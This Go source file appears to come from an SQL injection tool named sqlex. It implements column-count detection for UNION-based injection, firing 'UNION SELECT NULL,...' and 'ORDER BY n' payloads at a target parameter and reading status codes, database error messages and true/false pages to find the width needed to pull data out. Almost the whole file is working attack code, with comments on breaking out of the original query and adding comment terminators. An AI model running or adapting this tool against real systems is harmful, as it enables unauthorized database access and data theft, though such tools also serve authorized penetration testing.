// Package union determines how many columns a vulnerable SELECT returns.
//
// This is the first step of a UNION attack: a UNION only parses if both sides
// of it project the same number of columns, so the injected side has to be
// padded to exactly that width before it can carry data out. sqlex's
// extraction techniques are all inferential and never need the number, but an
// operator moving to a UNION payload by hand does, and the count is also a
// cheap, independent confirmation that the parameter really is concatenated
// into a SELECT rather than into something that merely errors on a quote.
package union

import (
	"context"
	"fmt"
	"strings"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/inject"
	"github.com/SobhanYasami/sqlex/internal/request"
	"github.com/SobhanYasami/sqlex/internal/utils"
)

// DefaultMaxColumns bounds both ramps. Real-world SELECTs in a filter clause
// are narrow; a target that accepts a padding this wide is answering "yes" to
// everything and the result would be meaningless anyway.
const DefaultMaxColumns = 30

// Probe records one padding width and how the target answered it.
type Probe struct {
	N        int
	Payload  string
	Status   int
	Length   int
	Accepted bool
	// Note explains a rejection ("HTTP 500", "MySQL error", "false page").
	Note string
}

// Result is the outcome of a column-count probe.
type Result struct {
	// Count is the agreed column count, or 0 when neither ramp concluded.
	Count int
	// UnionCount / OrderByCount are the two ramps' individual answers, kept
	// separately so a disagreement stays visible instead of being averaged
	// into a confident wrong number.
	UnionCount   int
	OrderByCount int
	// Payload is the full UNION payload that produced the extra NULL row.
	Payload string
	// NullList is the padding itself, e.g. "NULL,NULL,NULL".
	NullList string
	Probes   []Probe
	// OrderByRanOut records that the ORDER BY ramp accepted every ordinal it
	// tried without ever finding the boundary. That is not a measurement of
	// anything -- see the note in Detect -- so the count is withheld.
	OrderByRanOut bool
	// NoComment records that the confirmed vector carries no comment
	// terminator, which is the usual reason a UNION never parses: whatever
	// followed the injection point in the original statement is still there.
	NoComment bool
}

// Ctx carries everything a probe needs that is not per-request.
type Ctx struct {
	Inject inject.InjectCtx
	// Base is the unmodified response; TrueRef/FalseRef are the boolean
	// reference pages from detection, used to tell a surviving query from a
	// query the parser rejected on targets that swallow their errors.
	Base     *request.HTTPResponse
	TrueRef  *request.HTTPResponse
	FalseRef *request.HTTPResponse
	// Prefix and Suffix are the confirmed break-out and comment from the
	// injection vector, e.g. "' " and "-- wXyW".
	Prefix   string
	Suffix   string
	Backend  string
	TextOnly bool
	MaxCols  int
}

// fromClause is the dummy FROM that a bare SELECT needs on back ends which
// refuse a SELECT without one.
func fromClause(backend string) string {
	switch backend {
	case "Oracle":
		return " FROM DUAL"
	default:
		return ""
	}
}

// nullList returns "NULL,NULL,..." with n entries.
func nullList(n int) string {
	if n <= 0 {
		return ""
	}
	return strings.TrimSuffix(strings.Repeat("NULL,", n), ",")
}

// breakOut renders the prefix as a separator-safe lead-in.
//
// The payload is concatenated straight onto the parameter's original value, so
// whatever separates the two has to come from the prefix. A break-out like "' "
// carries its own space; an empty prefix (the vectors that inject a bare
// condition after a numeric value) carries nothing, and "1" + "UNION SELECT..."
// is the single token "1UNION". This mirrors what expandPayload does with an
// operator-supplied --prefix.
func breakOut(prefix string) string {
	if prefix == "" {
		return " "
	}
	if strings.HasSuffix(prefix, " ") {
		return prefix
	}
	return prefix + " "
}

// UnionPayload renders the padded UNION for a given width.
func UnionPayload(prefix, suffix, backend string, n int) string {
	return breakOut(prefix) + "UNION SELECT " + nullList(n) + fromClause(backend) + suffix
}

// orderByPayload renders the ORDER BY probe for a given ordinal.
func orderByPayload(prefix, suffix string, n int) string {
	return fmt.Sprintf("%sORDER BY %d%s", breakOut(prefix), n, suffix)
}

// Detect runs both ramps and reconciles them.
//
// The UNION ramp widens the padding until the query parses; the first width
// that parses is the column count. The ORDER BY ramp climbs ordinals until one
// is out of range; the last in-range ordinal is the column count. They fail in
// different ways — ORDER BY survives some filters that block UNION, UNION
// survives back ends that accept any ORDER BY ordinal — so running both and
// comparing is what makes the answer trustworthy.
//
// Either ramp reports a count only if it observed the boundary it was looking
// for. A ramp that ran to the ceiling without one measured nothing, and
// Result.Count is left at zero rather than filled with the ceiling.
func Detect(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	uctx Ctx,
) (*Result, error) {
	maxCols := uctx.MaxCols
	if maxCols <= 0 {
		maxCols = DefaultMaxColumns
	}
	res := &Result{}

	accepted := func(resp *request.HTTPResponse, payload string) (bool, string) {
		if resp == nil {
			return false, "no response"
		}
		if utils.LooksBlocked(resp.StatusCode, resp.Text) {
			return false, "blocked"
		}
		if uctx.Base != nil && resp.StatusCode != uctx.Base.StatusCode {
			return false, fmt.Sprintf("HTTP %d", resp.StatusCode)
		}
		// Strip the reflected payload before looking for error text: the
		// payload itself contains "SELECT" and "NULL" and would otherwise
		// match a signature on a target that echoes it back.
		body := utils.StripPayloadEcho(resp.Text, payload)
		if dbms := utils.SearchPossibleDBMSErrors(body); dbms != "" {
			return false, dbms + " error"
		}
		// Some targets return 200 and an empty result set for a query that
		// did not parse. That page is the false page, and the boolean
		// references from detection are exactly what distinguishes it.
		if uctx.TrueRef != nil && uctx.FalseRef != nil {
			if hit, ok := utils.BooleanDecide(uctx.TrueRef, uctx.FalseRef, resp, uctx.TextOnly); ok && !hit {
				return false, "false page"
			}
		}
		return true, ""
	}

	fire := func(payload string) (*request.HTTPResponse, error) {
		return inject.Expression(ctx, cfg, rs, client, uctx.Inject, payload, false)
	}

	// -- UNION ramp: first width that parses --
	for n := 1; n <= maxCols; n++ {
		if err := ctx.Err(); err != nil {
			return res, err
		}
		payload := UnionPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, n)
		resp, err := fire(payload)
		if err != nil {
			return res, fmt.Errorf("union probe n=%d: %w", n, err)
		}
		ok, note := accepted(resp, payload)
		res.Probes = append(res.Probes, Probe{
			N: n, Payload: payload, Status: resp.StatusCode,
			Length: len(resp.Text), Accepted: ok, Note: note,
		})
		if ok {
			res.UnionCount = n
			res.Payload = payload
			res.NullList = nullList(n)
			break
		}
	}

	// -- ORDER BY ramp: last ordinal in range --
	//
	// The boundary is the measurement: the ramp means something only if some
	// ordinal is eventually refused. Running to the ceiling with every ordinal
	// accepted means the target is not answering the question that was asked.
	// MySQL does this whenever the injection point is followed by more of the
	// original statement and there is no comment to cut it off: appending
	// "ORDER BY 16" to `WHERE id = 1 AND released=1` yields
	// `ORDER BY 16 AND released=1`, which MySQL parses as ordering by a boolean
	// *expression*. Every ordinal is legal, nothing is ever refused, and taking
	// the last one tried would report the probe ceiling as a column count.
	orderByFoundBoundary := false
	for n := 1; n <= maxCols; n++ {
		if err := ctx.Err(); err != nil {
			return res, err
		}
		payload := orderByPayload(uctx.Prefix, uctx.Suffix, n)
		resp, err := fire(payload)
		if err != nil {
			return res, fmt.Errorf("order by probe n=%d: %w", n, err)
		}
		ok, note := accepted(resp, payload)
		res.Probes = append(res.Probes, Probe{
			N: n, Payload: payload, Status: resp.StatusCode,
			Length: len(resp.Text), Accepted: ok, Note: note,
		})
		if !ok {
			orderByFoundBoundary = n > 1
			break
		}
		res.OrderByCount = n
	}
	if !orderByFoundBoundary {
		res.OrderByRanOut = res.OrderByCount >= maxCols
		res.OrderByCount = 0
	}

	res.NoComment = !hasCommentTerminator(uctx.Suffix)

	switch {
	case res.UnionCount > 0:
		// The UNION ramp is the direct evidence: it is the payload that
		// actually returns the extra row.
		res.Count = res.UnionCount
	case res.OrderByCount > 0:
		res.Count = res.OrderByCount
		res.NullList = nullList(res.Count)
		res.Payload = UnionPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, res.Count)
	}
	return res, nil
}

// hasCommentTerminator reports whether the vector's suffix ends the statement.
// Without one, anything the application appended after the injection point is
// still part of the query, and a UNION spliced in ahead of it will not parse
// however wide it is padded.
func hasCommentTerminator(suffix string) bool {
	s := strings.TrimSpace(suffix)
	return strings.HasPrefix(s, "--") || strings.HasPrefix(s, "#") || strings.HasPrefix(s, "/*")
}

// Agree reports whether both ramps concluded and concluded the same number.
func (r *Result) Agree() bool {
	return r.UnionCount > 0 && r.OrderByCount > 0 && r.UnionCount == r.OrderByCount
}
